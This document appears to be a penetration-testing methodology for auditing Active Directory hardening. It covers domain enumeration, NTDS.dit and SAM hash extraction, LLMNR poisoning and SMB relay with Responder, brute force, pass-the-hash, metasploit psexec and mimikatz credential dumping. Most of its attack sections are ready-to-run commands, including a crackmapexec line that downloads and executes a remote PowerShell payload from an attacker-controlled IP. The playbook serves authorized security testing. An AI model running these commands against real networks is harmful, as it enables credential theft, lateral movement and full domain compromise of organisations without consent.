# Test the Active Directory hardening
Complete state of the art:  
https://github.com/infosecn1nja/AD-Attack-Defense  
https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Active%20Directory%20Attack.md  

The ANSSI guide:  
https://www.cert.ssi.gouv.fr/uploads/guide-ad.html

## Scope
Checks include:
* Password policy
* Anonymous access
* SMB signing
* Secrets in GPO
* LAPS usage
* Current functional level
* ...

## Assessment
### Identify the Domain controller
Most of the time, the Domain controller is also the DHCP and the DNS.  
The Domain controller should respond at a DNS/NETBIOS/LLMNR query on the raw domain name. This domain name can be gathered using port 445 of the Windows machines in the network:
```
$ nbtscan 192.168.0.0/24  
# nmap -p 445 -sV -sC -n <IP>  
$ host mydomain.lan  
```
Also, consider a machine with ports 88 and/or 139 opened to probably be a domain controller.

### Test for anonymous access
```
$ rpcclient -U "%" (-W <DOMAIN_NAME>) <IP>
```

### Dump domain information
#### Using RPC
```
$ rpcclient -U <USERNAME>%<PASSWORD> (-W <DOMAIN_NAME>) <IP>
> enumdomusers                 // list user accounts
> enumdomgroups                // list groups
> queryusergroups <USERRID>    // get user's groups
> querygroupmem 0x200          // get members of the admin group
> querydominfo                 // general information about the domain
> querydispinfo                // description of the users of the domain (SOMETIMES PASSWORD CAN BE FOUND)
> queryuser <USERRID>          // get user info
> querygroup <GROUPRID>        // get groupinfo
> getdompwinfo                 // get domaine password policy
```

#### Using LDAP
The tool ldapdomaindump permits to extract all the useful information in csv, html and json formats:
```
python2 ldapdomaindump.py -u <domain>\\<user> -p <passwd> ldap://<ip_DC>:389
```
`PingCastle` is a great tool to dump the domain configuration and spot vulnerabilities. It needs to be run from a Windows system:
```
pingcastle.exe --healthcheck --server <DOMAIN_CONTROLLER_IP> --user <USERNAME> --password <PASSWORD> --advanced-live --nullsession
```

#### Using NTDS.dit
NTDS.dit is a file designed to domain controller replication. It contains all the internal configuration and can be parsed.  
To create this file you need an administrator/SYSTEM access to domaine controller and a powershell:
```
C:\>ntdsutil
ntdsutil: activate instance ntds
ntdsutil: ifm
ifm: create full c:\pentest
ifm: quit
ntdsutil: quit
``` 
Then extract hashes:
```
smbclient -U <USERNAME>%<PASSWORD> \\\\<DC_IP>\\C$ -c 'get "pentest\Active Directory\ntds.dit"'
smbclient -U <USERNAME>%<PASSWORD> \\\\<DC_IP>\\C$ -c 'get "pentest\registry\SECURITY"'
smbclient -U <USERNAME>%<PASSWORD> \\\\<DC_IP>\\C$ -c 'get "pentest\registry\SYSTEM"'
impacket-secretsdump -ntds pentest\\Active\ Directory\\ntds.dit -system pentest\\registry\\SYSTEM LOCAL > hashes.txt
```
The tool `BTA` is specifically designed to audit the informations inside the NTDS.dit file:
```
sudo service mongodb start
btaimport -t ReST -C ::mabase <PATH_TO_NTDS.dit>
```

### Test for permissive ACL on named pipes
https://hackinparis.com/data/slides/2017/2017_Cohen_Gil_The_forgotten_interface_Windows_named_pipes.pdf

### Test for credentials in SYSVOL
You can use `metasploit` to automatically parse the SYSVOL for credentials in the GPO:
```
msf > use post/windows/gather/credentials/gpp
```
More information at: https://adsecurity.org/?p=2288

### Test for SMB signing
Two possible dedicated tools are:
```
python RunFinger.py -i <IP_RANGE> > outputfile.txt
crackmapexec smb --gen-relay-list <IP_RANGE> > outputfile.txt
```

### Test for security issues due to low functional level
Old functional levels (like Windows Server 2003) use LM hashes to store password which is very unsecure and reversible.  
From a host hard drive, check if there is LM non empty hashes. Two useful tools are:
```
./pwdump.py <system hive> <SAM hive>   // if you run from a Live OS
msf> hashdump                          // if you run from a meterpreter session
```
An empty LM hash looks like:
```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:...
```

### Test for enabled local administrator
Since the machine is included in a domain, the local machine administrator should be disabled or different in every host (using LAPS).
From a host hard drive, check if the administrator password is empty. Two useful tools are:
```
./pwdump.py <system hive> <SAM hive>   // if you run from a Live OS
msf> hashdump                          // if you run from a meterpreter session
```
An empty hash looks (LM and NTLM) like:
```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
```

### Test for too permissive password policy
```
service mongodb start
btaimport -C ::mabase <PATH_TO_NTDS>
```

## Loot and pivoting
### Remote command execution
* WMI
```
Wmic /node:COMPUTER/user:DOMAIN\USER /password:PASSWORD process call create “COMMAND“
```
* PowerShell (WMI)
```
Invoke-WMIMethod -Class Win32_Process -Name Create –ArgumentList $COMMAND –ComputerName $COMPUTER -Credential $CRED
```
* WinRM
```
winrs –r:COMPUTER COMMAND
```
* PowerShell Remoting
```Invoke-Command –computername $COMPUTER -command { $COMMAND}
New-PSSession -Name PSCOMPUTER –ComputerName $COMPUTER; Enter-PSSession -Name PSCOMPUTER
```
### Localize weak point in the configuration
The tool `bloodhound` allows to quickly discover weak point in the active directory infrastructure. Given the domain configuration with the active session, it can find the hosts where interesting users are currently logged (like service account). By compromising these hosts (using known vulnerability, local admin access or privilege escalation), it can be possible to extract passwords of privileged users and get, at the end, a domain admin right.  

Domain configuration can be extracted in the good format using `https://github.com/fox-it/BloodHound.py`.  
```
python bloodhound.py -u <USERNAME> -p <PASSWORD> -d <DOMAIN_NAME> -dc <DOMAIN_CONTROLLER_HOSTNAME>
neo4j start
bloodhound
```
See a methodology: https://www.ernw.de/download/BloodHoundWorkshop/ERNW_DogWhispererHandbook.pdf  
    
The `carto` and `scanner` commands of `PingCastle` allow visual analysis of weak point.  
  
### RID cycling attack
Without the actual name of the users, you can try bruteforce based on RID guessing (https://github.com/trustedsec/ridenum)  
```
ridenum.py 192.168.1.50 500 50000
```

### Dictionary or Bruteforce attack
If the password policy does not set an attempt limitation, you can make a online bruteforce against the whole users' list on the Domain controler.  
Useful tools are:
```
msf > use auxiliary/scanner/smb/smb_login
patator
``` 
If you get a hashdump from LLMNR poisoning, meterpreter hashdump, etc. you can perform an offline attack. LM hashes are easier to break.
```
john <HASHDUMP_FILE> --format=nt-old                     // for LM hashes
john <HASHDUMP_FILE> --format=nt (--wordlist=$WORDLIST)  // for NT hashes
```

### NetBios and LLMNR poisoning
If SMB signing is not mandatory, you can intercept user account authentication attempt:
```
responder -I eth0 -v     // do a NetBios LLMNR poisoning and grab the challenge response hashes
```
The captured hashes can be reverted using tools like john the ripper or hashcat:
```
$ john --format=netntlmv2 (--wordlist=/usr/share/wordlists/rockyou.txt) <HASH_FILE>
```
Responder can also be configured to redirect user authentication. In `responder.conf`, set `SMB`,`HTTP` and `HTTPS` to `OFF` in the list of servers to start, then:
```
python MultiRelay.py -t <TARGET_IP> -u ALL
responder -I eth0 -v                         // run it in another shell
```

### Identify permissions of compromised accounts
```diff
- Contribution needed
```

### Admin credentials grabbed
Localize host where the credentials are valid:
```
crackmapexec -u <USERNAME> -p <PASSWORD> --shares <IP_RANGE>     
crackmapexec -u <USERNAME> -H <(NT)LM_HASH> --shares <IP_RANGE>  // for pass-the-hash technique
```
Connect to the remote targets. One useful way is `metasploit psexec` which allow `meterpreter` usage:
```
msf > use exploit/windows/smb/psexec
msf exploit(windows/smb/psexec) > set RHOST <IP>
msf exploit(windows/smb/psexec) > set SMBDomain <DOMAIN_NAME>
msf exploit(windows/smb/psexec) > set SMBUser <USERNAME>
msf exploit(windows/smb/psexec) > set SMBPass <PASS>
msf exploit(windows/smb/psexec) > run
```
From a remote admin access, quick win are:
* extract other passwords from the LSASS process using `mimikatz`  
```
crackmapexec -u <USERNAME> -p <PASSWORD> <IP_RANGE> -M mimikatz // for distributed pwn  
crackmapexec -d <DOMAIN> -u <USERNAME> -p <PASSWORD> <IP_RANGE> -X "Invoke-Expression (New-Object Net.Webclient).downloadstring('http://<MY_IP>/inv-mimidogz.ps1');Invoke-Mimidogz" // when mimikatz is detected
meterpreter> load kiwi                                           // from a meterpreter session
meterpreter> creds_all
```
* extract saved passwords using `laZagne`
* extract browser entire profile and reinject it in another instance under your control to browse as the victim (with its cookies, passwords, ...)  
https://support.mozilla.org/en-US/kb/back-and-restore-information-firefox-profiles
https://hellboundbloggers.com/backup-restore-google-chrome-profile/50609/
* extract local hashes with `metasploit hashdump`, `metasploit smart_hashdump` or `pwdump`



## Criticality
Domain controller can be attacked from any enrolled host in the network. So a malicious employee or a machine compromised by a malware can access to it.  
Every lack of security in the Active directory can lead to a full compromise of the entire network.

## Fix


## Resources
https://bitvijays.github.io/LFF-IPS-P3-Exploitation.html  
https://pen-testing.sans.org/blog/2013/04/25/smb-relay-demystified-and-ntlmv2-pwnage-with-python  
https://byt3bl33d3r.github.io/practical-guide-to-ntlm-relaying-in-2017-aka-getting-a-foothold-in-under-5-minutes.html  
https://github.com/DanMcInerney/icebreaker/blob/master/README.md  






